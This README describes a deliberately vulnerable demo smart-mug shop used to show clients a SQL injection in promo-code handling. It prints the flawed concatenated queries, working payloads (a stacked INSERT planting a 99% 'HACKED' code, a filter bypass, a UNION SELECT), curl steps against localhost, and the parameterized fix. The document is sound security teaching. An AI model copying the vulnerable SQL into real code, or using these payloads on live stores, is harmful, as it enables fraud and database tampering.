# MugStore — Security Demonstration Store

An isolated, polished demo e-commerce site for **connected (smart) mugs** — app-controlled,
self-heating, Bluetooth — used to show clients a real, high-impact web vulnerability in a way
non-technical stakeholders immediately understand. The connected-device theme ties the demo to
IoT / product security.

The demonstrated flaw is a **SQL injection (CWE-89, OWASP A03:2021 — Injection)** in the
promo-code handling. It replaces the project's earlier business-logic flaw (server trusting a
client-supplied discount), which is now fixed — the discount is derived server-side from the
promo code. The weakness is that the promo code flows into **string-concatenated SQL**.

> ⚠️ **Fictional products, simulated payments. Never deploy publicly or process real transactions.**
> The vulnerability is intentional and exists only for authorized penetration-testing / client demos.

## Stack

* **Backend:** Node.js (22+) + **Express**
* **Database:** **SQLite** via Node's built-in `node:sqlite` (`DatabaseSync`) — no native build needed, file `mugstore.db`
* **Frontend:** raw HTML / CSS / JS (plus a small Three.js mug-scroll hero)
* **Admin:** `/admin` accounting view — lists every persisted order with totals and revenue

### Database tables

| Table | Purpose |
|---|---|
| `products` | Catalog (7 items: 5 smart mugs + 2 accessories). |
| `promo_codes` | `code`, `discount_percent`, `label`, `active` (0 = disabled / internal). |
| `promo_attempts` | **Analytics log** of every code a visitor tries — written with a concatenated `db.exec()` (the stacked-injection sink). |
| `orders` / `order_items` | Persisted orders; the fraudulent order becomes a real record here. |

### Seeded promo codes

| Code | Discount | Active | Notes |
|---|---|---|---|
| `WELCOME10` | 10% | ✅ yes | The only legitimate, public code. |
| `STAFF50` | 50% | ❌ no | Internal — must never apply through normal validation. |
| `LAUNCH40` | 40% | ❌ no | Campaign not started. |

The disabled codes exist so the demo can **reach them via injection** (bypassing the `active = 1`
filter), and the headline move is to **create a brand-new code that isn't in the seed at all**.

## Run

```bash
cd mugstore
npm install        # installs Express (SQLite is built into Node 22+)
npm run seed       # creates & seeds mugstore.db (products + promo codes)
npm start          # or: node server.js
```

* Store:  **http://localhost:4000**
* Admin:  **http://localhost:4000/admin**

Orders persist in `mugstore.db` and survive restarts. To reset the demo, delete `mugstore.db`
(and `mugstore.db-wal` / `mugstore.db-shm`) and re-run `npm run seed`. These files are
git-ignored — a fresh clone rebuilds them from the seed.

---

## Where the flaw lives

`server.js` has **two injectable sinks**, both in the promo flow:

### 1. `lookupPromo()` — concatenated `SELECT` (read / bypass)

```js
const sql = `SELECT code, discount_percent, label
             FROM promo_codes
             WHERE code = '${code}' AND active = 1`;   // ← code is concatenated
return db.prepare(sql).get();
```

The code is validated server-side and only `active` codes are meant to apply — but the value is
concatenated, so a crafted code bypasses the `active = 1` filter or fabricates a discount.
(`prepare().get()` runs a single statement, so this sink **reads**, it can't write.)

### 2. `logPromoAttempt()` — concatenated `db.exec()` (stacked → write)

```js
db.exec(`INSERT INTO promo_attempts (code) VALUES ('${code}')`);   // ← db.exec runs MULTIPLE statements
```

Every tried code is logged here, and this runs **first** in `POST /api/apply-promo`. Unlike
`prepare().get()`, `db.exec()` executes **stacked statements** — so a payload can close the
`INSERT` and append its own, e.g. create a **new, persistent, active promo code**.

---

## The injection payloads

All are sent as the `code` value to **`POST /api/apply-promo`** (JSON body `{"code":"…"}`),
e.g. from Burp Suite Repeater.

### ★ Create a persistent attacker code (the headline demo)

```
x'); INSERT INTO promo_codes (code,discount_percent,label,active) VALUES ('HACKED',99,'Attacker code',1); --
```

Full JSON body:

```json
{"code":"x'); INSERT INTO promo_codes (code,discount_percent,label,active) VALUES ('HACKED',99,'Attacker code',1); --"}
```

The response still says **`Invalid promo code`** (the `SELECT` in `lookupPromo` errors on the
malformed value) — but the stacked `INSERT` already ran in `logPromoAttempt`. `HACKED` is now a
real, **active 99% code** in the database and works by name like any legitimate one.

### Other payloads (read-only, via `lookupPromo`)

| Goal | Payload |
|---|---|
| Activate a disabled internal code | `x' OR code='STAFF50' --` |
| Fabricate a one-off discount (no DB write) | `' UNION SELECT 'HACK',90,'x' --` |

---

## The client demo (step by step)

The recorded walkthrough uses **Burp Suite** against `POST /api/apply-promo`:

1. **The code doesn't exist.** Show the store, then in Burp send `{"code":"HACKED"}` → **404 `Invalid promo code`**. `HACKED` is not a real code.
2. **Inject it.** Send the stacked-`INSERT` payload above → response still says **`Invalid`**, but the code was silently planted in the database.
3. **The code is now active.** Send `{"code":"HACKED"}` again → **`200 OK`, `discountPercent: 99`**. The planted code is a real, active 99% discount.
4. **Use it & show impact.** In the browser, fill a cart (e.g. 1× Aurora + 1× Onyx + 1× Nomad Travel = **€327**), apply `HACKED` → **99% off, total €3.27**, checkout. Open **/admin** — the order is a real database record (€327 → €3.27), indistinguishable from a legitimate sale.

### Quick proof without a proxy (terminal)

Save the injection body to a file so the shell doesn't mangle the quotes:

```bash
cat > inject.json <<'EOF'
{"code":"x'); INSERT INTO promo_codes (code,discount_percent,label,active) VALUES ('HACKED',99,'Attacker code',1); --"}
EOF
```

```bash
# 1) HACKED does not exist yet -> 404 Invalid
curl -s -X POST http://localhost:4000/api/apply-promo \
  -H "Content-Type: application/json" -d '{"code":"HACKED"}'

# 2) Inject — plant a persistent 99% code (response still says "Invalid")
curl -s -X POST http://localhost:4000/api/apply-promo \
  -H "Content-Type: application/json" --data-binary @inject.json

# 3) HACKED is now a real, active code -> 200 OK, discountPercent 99
curl -s -X POST http://localhost:4000/api/apply-promo \
  -H "Content-Type: application/json" -d '{"code":"HACKED"}'

# 4) Check out with it -> €327 of mugs for €3.27
curl -s -X POST http://localhost:4000/api/checkout \
  -H "Content-Type: application/json" \
  -d '{"items":[{"id":"mug-ceramic-white","qty":1},{"id":"mug-matte-black","qty":1},{"id":"mug-travel-steel","qty":1}],"promoCode":"HACKED"}'
```

---

## The fix (for the "how to remediate" part of the talk)

Use **parameterized queries** everywhere user input touches SQL, and never build statements by
string concatenation. Also don't route user input through `db.exec()` (which allows stacked
statements) — use a single prepared statement.

```js
// lookupPromo — bind the value; the active filter stays in SQL
const promo = db.prepare(
  'SELECT code, discount_percent, label FROM promo_codes WHERE code = ? AND active = 1'
).get(code);

// logPromoAttempt — prepared statement, one statement only
db.prepare('INSERT INTO promo_attempts (code) VALUES (?)').run(code);
```

With binding, the payload is stored/compared as a literal string — the `active = 1` filter can't
be bypassed, no stacked statement runs, and `HACKED` is never created.
